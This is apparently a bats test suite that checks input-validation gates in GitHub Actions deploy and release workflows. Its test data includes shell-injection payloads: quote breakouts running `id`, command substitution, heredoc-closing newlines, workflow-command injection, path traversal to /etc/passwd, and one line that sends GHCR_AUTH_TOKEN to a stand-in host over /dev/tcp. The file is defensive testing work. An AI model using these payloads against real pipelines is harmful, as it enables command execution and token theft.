#!/usr/bin/env bats
# Exercises the REAL "Validate caller inputs" step of docker-deploy-ssh.yml by extracting its
# `run:` block from the YAML and executing it, rather than reimplementing the logic here (which
# could drift). Same extraction approach as .github/scripts/lint-composite-actions.sh.
#
# Every payload below was demonstrated to execute before this gate existed: `deploy_path` and
# `api_tag` reach `ssh "..." "mkdir -p '<v>'"` and `printf 'API_IMAGE=%s\n' '<v>'` inside the
# `ssh <<'ENDSSH'` heredoc. A quoted heredoc does NOT protect them, because ${{ }} is substituted
# into the script text before any shell parses it.

setup() {
  REPO_ROOT="$(cd "$(dirname "$BATS_TEST_FILENAME")/../.." && pwd)"
  WF="$REPO_ROOT/.github/workflows/docker-deploy-ssh.yml"
  # Without yq the extraction returns empty and every case fails with "gate step not found",
  # which names the wrong cause. make test-bats only checks for bats, not yq.
  command -v yq >/dev/null 2>&1 || { echo "yq is required by this suite (see scripts/bootstrap.sh)" >&2; return 1; }
  GATE="$(yq eval '.jobs.deploy.steps[] | select(.name == "Validate caller inputs") | .run' "$WF")"
  [ -n "$GATE" ] || { echo "gate step not found in $WF" >&2; return 1; }
}

# Runs the real gate with valid defaults, overriding one variable with the payload.
gate_with() {
  local var="$1" value="$2"
  DEPLOY_ENVIRONMENT=homologation \
  DEPLOY_PATH=/srv/stacks/app \
  SERVICE_NAME=api \
  COMPOSE_FILE=docker-compose.yml \
  COMPOSE_ENV_FILE=.env \
  RUNTIME_ENV_FILENAME=.env.backend \
  API_IMAGE=ghcr.io/owner/app \
  API_TAG=v1.2.3 \
  HEALTH_URL=https://example.test/health \
  env "$var=$value" bash -c "$GATE"
}

@test "control: a fully valid input set passes" {
  run gate_with API_TAG v1.2.3
  [ "$status" -eq 0 ]
}

@test "empty is allowed only for the inputs that are actually optional" {
  # health_url is required: false, and the health-check job is gated on it being non-empty.
  run gate_with HEALTH_URL ""
  [ "$status" -eq 0 ]
  # api_tag/api_image/deploy_path are required: true — see the dedicated case further down.
  run gate_with API_TAG ""
  [ "$status" -eq 1 ]
}

@test "api_tag: naive single-quote breakout is refused" {
  run gate_with API_TAG "v1'; id; echo '"
  [ "$status" -eq 1 ]
}

@test "api_tag: the adapted payload that traversed the consumer's resolve step is refused" {
  run gate_with API_TAG "v1'\"'\"'; id; echo '\"'\"'"
  [ "$status" -eq 1 ]
}

@test "api_tag: newline + ENDSSH (closes the remote heredoc, runs on the deploy runner) is refused" {
  run gate_with API_TAG "$(printf 'v1\nENDSSH\nid\n')"
  [ "$status" -eq 1 ]
}

@test "api_image: single-quote breakout that exfiltrated GHCR_PAT is refused" {
  run gate_with API_IMAGE "ghcr.io/o/i'; printf %s \"\$GHCR_AUTH_TOKEN\" >/dev/tcp/x/1; echo '"
  [ "$status" -eq 1 ]
}

@test "deploy_path: single-quote breakout in the mkdir step is refused" {
  run gate_with DEPLOY_PATH "/srv/stacks/app'; id; echo '"
  [ "$status" -eq 1 ]
}

@test "deploy_path: command substitution (runs on the runner, inside double quotes) is refused" {
  run gate_with DEPLOY_PATH '/srv/stacks/$(id)'
  [ "$status" -eq 1 ]
}

@test "deploy_path: must be absolute, and '..' is refused" {
  run gate_with DEPLOY_PATH "srv/stacks/app"
  [ "$status" -eq 1 ]
  run gate_with DEPLOY_PATH "/srv/../etc"
  [ "$status" -eq 1 ]
}

@test "health_url: backtick substitution is refused" {
  run gate_with HEALTH_URL 'https://x.test/`id`'
  [ "$status" -eq 1 ]
}

@test "service_name: shell metacharacters and uppercase are refused" {
  run gate_with SERVICE_NAME "api; id"
  [ "$status" -eq 1 ]
  run gate_with SERVICE_NAME "API"
  [ "$status" -eq 1 ]
}

@test "compose_env_file / runtime_env_filename must look like a dotfile" {
  run gate_with COMPOSE_ENV_FILE "../../etc/passwd"
  [ "$status" -eq 1 ]
  run gate_with RUNTIME_ENV_FILENAME "env.backend; id"
  [ "$status" -eq 1 ]
}

@test "required inputs are refused when empty" {
  run gate_with SERVICE_NAME ""
  [ "$status" -eq 1 ]
  run gate_with COMPOSE_FILE ""
  [ "$status" -eq 1 ]
}

# ---------------------------------------------------------------------------
# github-release.yml: VERSION reaches `git rev-parse "<tag>"`, `git tag -a "<tag>"` and a
# github-script body as interpolated text, in a job with contents: write. It is caller-supplied
# either way — inputs.release_version, or whatever package.json's version field holds.

setup_release_gate() {
  REPO_ROOT="$(cd "$(dirname "$BATS_TEST_FILENAME")/../.." && pwd)"
  RELEASE_WF="$REPO_ROOT/.github/workflows/github-release.yml"
  command -v yq >/dev/null 2>&1 || { echo "yq is required by this suite (see scripts/bootstrap.sh)" >&2; return 1; }
  RGATE="$(yq eval '.jobs.release.steps[] | select(.id == "vars") | .run' "$RELEASE_WF")"
  [ -n "$RGATE" ] || { echo "vars step not found in $RELEASE_WF" >&2; return 1; }
}

release_gate_with() {
  setup_release_gate
  local tmp rc; tmp="$(mktemp -d)"
  # GITHUB_OUTPUT must exist; package.json is never read when release_version is set.
  GITHUB_OUTPUT="$tmp/out" RELEASE_VERSION="$1" bash -c "$RGATE"
  rc=$?
  rm -rf "$tmp"
  return "$rc"
}

@test "release: plain semver is accepted" {
  run release_gate_with "1.2.3"
  [ "$status" -eq 0 ]
}

@test "release: semver with prerelease/build metadata is accepted" {
  run release_gate_with "1.2.3-rc.1"
  [ "$status" -eq 0 ]
  run release_gate_with "1.2.3+build.5"
  [ "$status" -eq 0 ]
}

@test "release: semver with BOTH prerelease and build metadata is accepted" {
  # Regressão: a primeira versão deste portão usava ([-+]…)? — um sufixo só — e recusava
  # estes dois, que são semver válido e que o código anterior ao portão aceitava.
  run release_gate_with "1.2.3-rc.1+build.5"
  [ "$status" -eq 0 ]
  run release_gate_with "1.0.0-beta+exp.sha.5114f85"
  [ "$status" -eq 0 ]
}

@test "release: the error message cannot emit workflow commands" {
  # `echo "::error::… (got: $VERSION)"` com newline no valor emitiria ::… próprio no log.
  run release_gate_with "$(printf '1.0.0\n::set-output name=x::y\n')"
  [ "$status" -eq 1 ]
  [[ "$output" != *"::set-output"* ]]
}

@test "release: command substitution in the version is refused" {
  # Deliberately no `[ ! -e PWN_REL ]` here: the value is passed as an environment variable and
  # never evaluated by any shell, so the file could not appear even with the gate removed. That
  # assertion reads as proof of non-execution and proves nothing. The execution evidence lives in
  # the attack harness, not here; this case only pins the gate's verdict.
  run release_gate_with '1.0.0$(id>PWN_REL)'
  [ "$status" -eq 1 ]
}

@test "release: backtick substitution in the version is refused" {
  run release_gate_with '1.0.0`id`'
  [ "$status" -eq 1 ]
}

@test "release: newline injecting an extra GITHUB_OUTPUT key is refused" {
  run release_gate_with "$(printf '1.0.0\nexists=true\n')"
  [ "$status" -eq 1 ]
}

@test "release: a non-semver string is refused outright" {
  run release_gate_with "latest"
  [ "$status" -eq 1 ]
}

# ---------------------------------------------------------------------------
# The health-check job runs on its own runner and never executes the deploy job's gate. Before
# this was fixed, HEALTH_URL='${{ inputs.health_url }}' let a single quote break out and execute
# there, and health_retries/health_interval were protected only by `type: number` coercion.

@test "health-check job passes its inputs through env:, not into the script text" {
  REPO_ROOT="$(cd "$(dirname "$BATS_TEST_FILENAME")/../.." && pwd)"
  WF="$REPO_ROOT/.github/workflows/docker-deploy-ssh.yml"
  command -v yq >/dev/null 2>&1 || skip "yq required"
  run yq eval '.jobs.health-check.steps[0].run' "$WF"
  [ "$status" -eq 0 ]
  # No GitHub expression may survive inside this job's script text.
  [[ "$output" != *'${{'* ]]
  # And the values must arrive as env entries instead.
  run yq eval '.jobs.health-check.steps[0].env | keys | .[]' "$WF"
  [[ "$output" == *"HEALTH_URL"* ]]
  [[ "$output" == *"MAX_RETRIES"* ]]
  [[ "$output" == *"HEALTH_INTERVAL"* ]]
}

@test "health-check script survives a quote payload in health_url without executing it" {
  REPO_ROOT="$(cd "$(dirname "$BATS_TEST_FILENAME")/../.." && pwd)"
  command -v yq >/dev/null 2>&1 || skip "yq required"
  HC="$(yq eval '.jobs.health-check.steps[0].run' "$REPO_ROOT/.github/workflows/docker-deploy-ssh.yml")"
  local tmp; tmp="$(mktemp -d)"
  # A fake curl keeps the loop out of the network and records the URL it was handed.
  printf '#!/usr/bin/env bash\nprintf "%%s" "${*: -1}" > %s/seen\nprintf "500"\n' "$tmp" > "$tmp/curl"
  chmod +x "$tmp/curl"
  run env PATH="$tmp:$PATH" MAX_RETRIES=1 HEALTH_INTERVAL=0 \
    HEALTH_URL="https://x.test/'; id > $tmp/PWNED; echo '" bash -c "$HC"
  [ ! -e "$tmp/PWNED" ]                       # the payload never ran
  [ "$(cat "$tmp/seen")" = "https://x.test/'; id > $tmp/PWNED; echo '" ]  # curl got it as one opaque argument
  rm -rf "$tmp"
}

@test "gate: service_name accepts an underscore (compose service names use them)" {
  run gate_with SERVICE_NAME "web_api"
  [ "$status" -eq 0 ]
}

@test "gate: env-file inputs accept a non-dot name and a subpath" {
  run gate_with COMPOSE_ENV_FILE "production.env"
  [ "$status" -eq 0 ]
  run gate_with RUNTIME_ENV_FILENAME "env/homolog.env"
  [ "$status" -eq 0 ]
}

@test "gate: '..' is refused in the env-file inputs too, not only in the path inputs" {
  run gate_with COMPOSE_ENV_FILE "../../etc/passwd"
  [ "$status" -eq 1 ]
  run gate_with RUNTIME_ENV_FILENAME "a/../../b.env"
  [ "$status" -eq 1 ]
}

@test "gate: the three required:true inputs are refused when empty" {
  # GitHub accepts an empty string for a required input, so the gate is where that is enforced.
  run gate_with DEPLOY_PATH ""
  [ "$status" -eq 1 ]
  run gate_with API_IMAGE ""
  [ "$status" -eq 1 ]
  run gate_with API_TAG ""
  [ "$status" -eq 1 ]
}

# ---------------------------------------------------------------------------
# The "Check if tag exists" step had no test at all, which is why a broken version of it passed
# the whole suite. It decides whether the release is created, so a false "exists" silently skips
# the release instead of failing.

exists_step() {
  REPO_ROOT="$(cd "$(dirname "$BATS_TEST_FILENAME")/../.." && pwd)"
  command -v yq >/dev/null 2>&1 || skip "yq required"
  yq eval '.jobs.release.steps[] | select(.id == "exists") | .run' \
    "$REPO_ROOT/.github/workflows/github-release.yml"
}

# Runs the real step in a throwaway repo and echoes what it wrote to GITHUB_OUTPUT.
run_exists() {
  local tag="$1" make_tag="${2:-}" step out d
  step="$(exists_step)"
  d="$(mktemp -d)"
  (
    cd "$d" || exit 1
    git init -q .
    git -c user.email=t@t -c user.name=t commit -q --allow-empty -m init
    [ -n "$make_tag" ] && git -c user.email=t@t -c user.name=t tag -a "$make_tag" -m x --
    GITHUB_OUTPUT="$d/out" TAG="$tag" bash -c "$step"
  ) >/dev/null 2>&1
  out="$(cat "$d/out" 2>/dev/null)"
  rm -rf "$d"
  printf '%s' "$out"
}

@test "exists step: reports false for a tag that is not there" {
  run run_exists "v1.2.3"
  [ "$output" = "exists=false" ]
}

@test "exists step: reports true for a tag that is there" {
  run run_exists "v1.2.3" "v1.2.3"
  [ "$output" = "exists=true" ]
}

@test "exists step: a git-describe-shaped tag is not mistaken for an existing tag" {
  # `git rev-parse --verify refs/tags/v1.2.3-5-g<sha>` returns 0 in a repo with ZERO tags, because
  # git resolves the -g<sha> suffix as a describe expression. That reported exists=true and
  # skipped the release. Only `git show-ref --verify` looks the ref itself up.
  #
  # The sha MUST come from the same repository the step runs in. An earlier version built a second
  # throwaway repo to read a sha from; the two commits only share a sha when they land in the same
  # second, so the payload stopped resolving whenever the clock ticked between them and the test
  # went green against the broken step. Measured: 3 of 100 runs passed with the bug present.
  REPO_ROOT="$(cd "$(dirname "$BATS_TEST_FILENAME")/../.." && pwd)"
  command -v yq >/dev/null 2>&1 || skip "yq required"
  local step out d; step="$(exists_step)"
  d="$(mktemp -d)"
  out="$(
    cd "$d" || exit 1
    git init -q .
    git -c user.email=t@t -c user.name=t commit -q --allow-empty -m init
    GITHUB_OUTPUT="$d/out" TAG="v1.2.3-5-g$(git rev-parse --short HEAD)" bash -c "$step" >/dev/null 2>&1
    cat "$d/out"
  )"
  rm -rf "$d"
  [ "$out" = "exists=false" ]
}

@test "gate: a path input naming a directory is refused (chmod 600 '.' would lock the deploy dir)" {
  run gate_with RUNTIME_ENV_FILENAME "."
  [ "$status" -eq 1 ]
  run gate_with RUNTIME_ENV_FILENAME "./"
  [ "$status" -eq 1 ]
  run gate_with COMPOSE_ENV_FILE "env/"
  [ "$status" -eq 1 ]
  run gate_with COMPOSE_ENV_FILE "env/."
  [ "$status" -eq 1 ]
}
